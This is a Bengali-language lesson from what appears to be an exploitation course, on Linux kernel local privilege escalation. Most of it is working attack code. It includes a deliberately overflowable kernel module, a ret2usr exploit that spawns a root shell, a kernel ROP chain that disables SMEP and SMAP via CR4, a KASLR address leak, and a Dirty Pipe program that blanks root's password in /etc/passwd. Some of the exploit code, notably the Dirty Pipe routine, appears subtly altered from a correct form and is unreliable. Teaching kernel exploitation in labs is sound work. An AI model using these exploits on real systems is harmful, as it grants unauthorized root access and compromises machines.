# ক্লাস ০৫: Linux Kernel Exploitation — Local Privilege Escalation 🐧👑

> **লেভেল:** Elite | **প্রয়োজনীয় জ্ঞান:** C, Kernel basics, ROP, Heap

---

## 🎯 এই ক্লাসে যা শিখবেন

- Linux Kernel architecture ও attack surface
- Kernel module development ও debugging
- Kernel heap (SLUB allocator) exploitation
- ret2usr technique
- SMEP, SMAP, KASLR bypass
- Dirty Pipe (CVE-2022-0847) বিশ্লেষণ

---

## ১. Kernel Attack Surface

```
User Space → Kernel Space — কোথায় বাগ?
┌────────────────────────────────────┐
│         User Space                 │
│  processes, libraries, syscalls    │
├────────────────────────────────────┤ ← syscall interface
│         Kernel Space               │
│  ├── Syscall handlers ← ভালনারেবল  │
│  ├── Device drivers ← সবচেয়ে বেশি │
│  ├── File systems                  │
│  ├── Networking stack              │
│  ├── Kernel modules (.ko)          │
│  └── eBPF (powerful, often vuln)   │
└────────────────────────────────────┘

LPE (Local Privilege Escalation) Goals:
├── commit_creds(prepare_kernel_cred(0)) → uid=0
├── Overwrite process credentials
└── Return to user space as root
```

---

## ২. Kernel Development Environment Setup

```bash
# ─── Kernel Debug VM তৈরি ───────────────────────────────────
# QEMU + custom kernel build করুন

# 1. Kernel source ডাউনলোড
git clone https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git
# অথবা specific version:
wget https://cdn.kernel.org/pub/linux/kernel/v5.x/linux-5.15.tar.xz

# 2. Kernel config (debug সংস্করণ)
make defconfig
./scripts/config --enable CONFIG_DEBUG_INFO
./scripts/config --enable CONFIG_GDB_SCRIPTS
./scripts/config --enable CONFIG_KASAN        # Kernel Address Sanitizer
./scripts/config --disable CONFIG_KASLR      # Debug এ KASLR off
./scripts/config --disable CONFIG_SMEP       # SMEP off (পরে on করুন)
make -j$(nproc)

# 3. Root filesystem তৈরি (BusyBox)
git clone https://git.busybox.net/busybox
cd busybox && make defconfig && make -j4 install

# 4. QEMU তে boot করুন
qemu-system-x86_64 \
  -kernel arch/x86/boot/bzImage \
  -initrd rootfs.cpio.gz \
  -append "console=ttyS0 nokaslr nopti nosmap nosmep" \
  -nographic \
  -m 256M \
  -s -S  # GDB debug port listen

# 5. GDB তে connect
gdb vmlinux
(gdb) add-auto-load-safe-path /path/to/linux/scripts/gdb/
(gdb) target remote :1234
(gdb) lx-symbols        # kernel symbols লোড
(gdb) c
```

---

## ৩. Vulnerable Kernel Module লিখুন

```c
// vuln_module.c — ইন্টেনশনালি ভালনারেবল
#include <linux/init.h>
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/uaccess.h>
#include <linux/slab.h>

MODULE_LICENSE("GPL");

#define DEVICE_NAME "vuln"
#define BUF_SIZE    64

static int major;
static char kbuf[BUF_SIZE];   // ❌ ছোট buffer

static ssize_t vuln_write(struct file *f, const char __user *buf,
                           size_t len, loff_t *off) {
    // ❌ Stack Overflow: কোনো bounds check নেই!
    copy_from_user(kbuf, buf, len);
    return len;
}

static struct file_operations fops = {
    .write = vuln_write,
};

static int __init vuln_init(void) {
    major = register_chrdev(0, DEVICE_NAME, &fops);
    printk(KERN_INFO "vuln: registered with major %d\n", major);
    return 0;
}
```

```bash
# Module compile করুন
make -C /lib/modules/$(uname -r)/build M=$(pwd) modules

# Load করুন
sudo insmod vuln_module.ko
ls /dev/vuln  # device file

# crash দেখুন:
python3 -c "print('A'*200)" | sudo tee /dev/vuln
# → Kernel panic!
```

---

## ৪. ret2usr — কার্নেল থেকে User Space Jump

```
ret2usr পদ্ধতি (SMEP বন্ধ থাকলে):
1. User space এ shellcode রাখুন (commit_creds)
2. Kernel vulnerability দিয়ে RIP = user-space shellcode address
3. Shellcode চলে → root credentials সেট করে
4. return_to_user → shell পান
```

```c
// kernel_exploit.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/mman.h>

// Kernel symbol addresses (cat /proc/kallsyms)
#define COMMIT_CREDS     0xffffffff810a9b40UL
#define PREPARE_KERNEL_CRED 0xffffffff810a9ef0UL

typedef int (*commit_creds_t)(unsigned long cred);
typedef unsigned long (*prepare_kernel_cred_t)(unsigned long cred);

// ─── Shellcode: root credentials তৈরি করুন ─────────────
void __attribute__((regparm(3))) shellcode() {
    // commit_creds(prepare_kernel_cred(0))
    commit_creds_t commit_creds = (commit_creds_t)COMMIT_CREDS;
    prepare_kernel_cred_t prepare_cred =
        (prepare_kernel_cred_t)PREPARE_KERNEL_CRED;

    commit_creds(prepare_cred(0));  // uid = 0 (root)
}

// ─── Restore kernel registers (return to user) ───────────
// iretq দিয়ে kernel → user space ফিরুন
unsigned long user_cs, user_ss, user_sp, user_rflags;

void save_state() {
    asm(
        "mov user_cs, cs;"
        "mov user_ss, ss;"
        "mov user_sp, rsp;"
        "pushf; pop user_rflags;"
    );
}

void shell() {
    if (getuid() == 0) {
        printf("[!] ROOT! Launching shell...\n");
        system("/bin/bash");
    } else {
        printf("[-] Not root. Exploit failed.\n");
    }
}

int main() {
    save_state();

    int fd = open("/dev/vuln", O_WRONLY);

    // Overflow payload:
    char payload[200];
    memset(payload, 'A', sizeof(payload));

    // RIP → shellcode
    *(unsigned long*)(payload + 72) = (unsigned long)shellcode;

    // iretq frame: RIP, CS, RFLAGS, RSP, SS
    *(unsigned long*)(payload + 80) = (unsigned long)shell;   // RIP (after escalate)
    *(unsigned long*)(payload + 88) = user_cs;
    *(unsigned long*)(payload + 96) = user_rflags;
    *(unsigned long*)(payload + 104) = user_sp;
    *(unsigned long*)(payload + 112) = user_ss;

    write(fd, payload, sizeof(payload));
    close(fd);
    return 0;
}
```

---

## ৫. SMEP/SMAP Bypass — Kernel ROP

```
SMEP (Supervisor Mode Execution Prevention):
- Kernel mode এ user-space code execute করা যায় না
- CR4 register এর bit 20 কন্ট্রোল করে

SMEP Bypass পদ্ধতি:
1. Kernel Stack Pivot + ROP chain
2. CR4 এর SMEP bit clear করুন: mov cr4, reg (bit 20 = 0)
3. তারপর ret2usr

SMAP (Supervisor Mode Access Prevention):
- Kernel mode এ user-space memory read/write যায় না
- CR4 bit 21

Bypass: native_write_cr4() দিয়ে অথবা CR4 overwrite gadget
```

```python
#!/usr/bin/env python3
# kernel_rop.py — SMEP bypass দিয়ে kernel ROP

import struct, os

def p64(x): return struct.pack("<Q", x)

# /proc/kallsyms থেকে addresses
COMMIT_CREDS       = 0xffffffff810a9b40
PREPARE_KERNEL_CRED = 0xffffffff810a9ef0
NATIVE_WRITE_CR4   = 0xffffffff810636b0

# ROP gadgets (objdump -d vmlinux | grep -A1 "pop rdi\|pop rcx")
POP_RDI_RET        = 0xffffffff810d2e4f  # pop rdi ; ret
POP_RCX_RET        = 0xffffffff810d0c69  # pop rcx ; ret
MOV_CR4_RCX        = 0xffffffff81063a25  # mov cr4, rcx ; ret
SWAPGS_RET         = 0xffffffff81a00f9e  # swapgs ; ret
IRETQ              = 0xffffffff81050ac2  # iretq

# CR4 value with SMEP/SMAP disabled (bit 20, 21 = 0)
CR4_NOSMEP = 0x406f0  # original value & ~(SMEP|SMAP)

# ROP chain তৈরি করুন
rop  = p64(POP_RCX_RET)           # pop rcx
rop += p64(CR4_NOSMEP)             # rcx = CR4 value (SMEP disabled)
rop += p64(NATIVE_WRITE_CR4)       # native_write_cr4(rcx)

rop += p64(POP_RDI_RET)            # pop rdi
rop += p64(0)                      # rdi = 0
rop += p64(PREPARE_KERNEL_CRED)    # prepare_kernel_cred(0) → rax = cred
rop += p64(COMMIT_CREDS)           # commit_creds(rax)

rop += p64(SWAPGS_RET)             # kernel → user GS swap
rop += p64(IRETQ)                  # kernel → user mode
# (iretq frame: RIP, CS, RFLAGS, RSP, SS — append করুন)
```

---

## ৬. KASLR Bypass — Kernel Address Leak

```c
// KASLR: Kernel base address প্রতিবার random
// Bypass: kernel address কোনোভাবে leak করুন

// পদ্ধতি ১: /proc/kallsyms (root এই ছাড়া কাজ নাও হতে পারে)
// পদ্ধতি ২: dmesg (kernel log leak)
// পদ্ধতি ৩: Side-channel (Spectre-v1 style)
// পদ্ধতি ৪: Exploit এর মধ্যে infoleak bug ব্যবহার

// উদাহরণ: /proc/kallsyms পড়া (যদি accessible)
FILE *f = fopen("/proc/kallsyms", "r");
char sym_name[128];
unsigned long sym_addr;
char sym_type;
while (fscanf(f, "%lx %c %s", &sym_addr, &sym_type, sym_name) == 3) {
    if (strcmp(sym_name, "commit_creds") == 0) {
        printf("commit_creds: %lx\n", sym_addr);
        // kaslr_offset = sym_addr - STATIC_COMMIT_CREDS_ADDR
    }
}
```

---

## ৭. Dirty Pipe (CVE-2022-0847) বিশ্লেষণ

```c
// Dirty Pipe — Linux 5.8+ এ /etc/passwd লিখতে পারবেন!
// লেখক: Max Kellermann
// Bug: pipe buffer এ PIPE_BUF_FLAG_CAN_MERGE flag ভুলভাবে থাকে
// → read-only file এ write করা যায়!

#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static void prepare_pipe(int p[2]) {
    if (pipe(p)) abort();
    const unsigned pipe_size = fcntl(p[1], F_GETPIPE_SZ);

    // pipe পূর্ণ করুন যাতে CAN_MERGE flag সেট হয়
    static char buffer[4096];
    for (unsigned r = pipe_size; r > 0;) {
        unsigned n = r < sizeof(buffer) ? r : sizeof(buffer);
        if (n != write(p[1], buffer, n)) abort();
        r -= n;
    }
    // pipe drain করুন
    for (unsigned r = pipe_size; r > 0;) {
        unsigned n = r < sizeof(buffer) ? r : sizeof(buffer);
        if (n != read(p[0], buffer, n)) abort();
        r -= n;
    }
}

int main(int argc, char** argv) {
    // /etc/passwd এ root entry modify করুন
    const char *path = "/etc/passwd";
    const char *data = "root::0:0:root:/root:/bin/bash\n";

    int fd = open(path, O_RDONLY);
    int p[2];
    prepare_pipe(p);

    // offset 1 থেকে write (page cache এ CAN_MERGE exploit)
    write(p[1], data, strlen(data));
    splice(fd, NULL, p[1], NULL, 1, 0);

    printf("[+] /etc/passwd modified! Run: su -\n");
    close(fd);
    close(p[0]); close(p[1]);
    return 0;
}
```

---

## ৮. eBPF Exploitation (Modern Attack)

```c
// eBPF — kernel programmability (এবং attack surface!)
// verifier bug → arbitrary kernel memory r/w

// eBPF program (বাজে input):
struct bpf_insn insns[] = {
    // Verifier কে বোকা বানানোর instruction sequence
    // → OOB access → kernel memory corruption
    BPF_MOV64_IMM(BPF_REG_0, 0),
    BPF_EXIT_INSN(),
};

// বিখ্যাত eBPF CVEs:
// CVE-2021-3490 — eBPF ALU32 bounds tracking
// CVE-2022-23222 — eBPF pointer arithmetic
// CVE-2023-0461 — eBPF verifier type confusion
```

---

## ৯. Kernel Exploit Resources

```
শেখার সেরা রিসোর্স:

Challenges:
├── pwn.college — Kernel Exploitation module (FREE)
├── Linux Kernel Exploitation workshop — github.com/cloudburst/lkcd
├── kernel-exploit-factory — real CVE exploits
└── CTF: kernel PWN categories

Documentation:
├── "Linux Kernel Exploitation" by @xairy (GitHub)
├── "A Guide to Kernel Exploitation" — Enrico Perla
├── Google Project Zero blog posts
└── pax/grsecurity documentation

Videos:
├── LiveOverflow — Kernel Exploitation series
├── ret2systems training (paid)
└── WCTF / HITB kernel challenges writeups
```

---

## ✅ চেকলিস্ট

- [ ] QEMU + Debug kernel তৈরি করেছি
- [ ] Vulnerable kernel module লিখতে পারি
- [ ] commit_creds(prepare_kernel_cred(0)) বুঝি
- [ ] ret2usr exploit কাজ করেছে (SMEP off)
- [ ] SMEP bypass এর জন্য kernel ROP বুঝি
- [ ] KASLR bypass কোন পদ্ধতিতে হয় জানি
- [ ] Dirty Pipe কিভাবে কাজ করে বুঝি
- [ ] pwn.college kernel module সম্পন্ন করেছি

---

[⬅️ Class 04: Browser Exploitation](class-04.md) | [🏠 হোম](README.md) | [➡️ Class 06: IDA Pro & RE](class-06.md)
